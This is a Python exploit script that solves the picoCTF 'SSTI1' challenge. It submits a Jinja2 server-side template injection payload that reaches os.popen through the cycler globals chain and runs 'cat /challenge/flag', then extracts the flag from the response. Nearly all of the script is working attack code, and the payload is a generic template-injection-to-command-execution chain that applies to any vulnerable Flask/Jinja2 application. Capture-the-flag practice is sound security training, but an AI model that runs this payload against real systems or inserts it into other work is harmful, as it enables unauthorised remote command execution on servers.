#!/usr/bin/env python3
"""
picoCTF SSTI1: Flask/Jinja2 EXECUTED-class bug in the announcement content.
The content field is rendered as a template, so a Jinja globals chain runs a
shell command to read /challenge/flag.
"""
import re
import sys
import time

import requests


BASE = sys.argv[1] if len(sys.argv) > 1 else "http://rescued-float.picoctf.net:63866"
FLAG_RE = re.compile(r"picoCTF\{[^}]+\}")


def main() -> None:
    started = time.monotonic()
    session = requests.Session()
    payload = "{{cycler.__init__.__globals__.os.popen('cat /challenge/flag').read()}}"

    response = session.post(
        BASE + "/",
        data={"content": payload},
        allow_redirects=True,
        timeout=15,
    )
    response.raise_for_status()

    match = FLAG_RE.search(response.text)
    if not match:
        print(response.text)
        raise SystemExit("flag not found in response")

    print(match.group(0))
    print(f"runtime: {time.monotonic() - started:.1f}s")


if __name__ == "__main__":
    main()
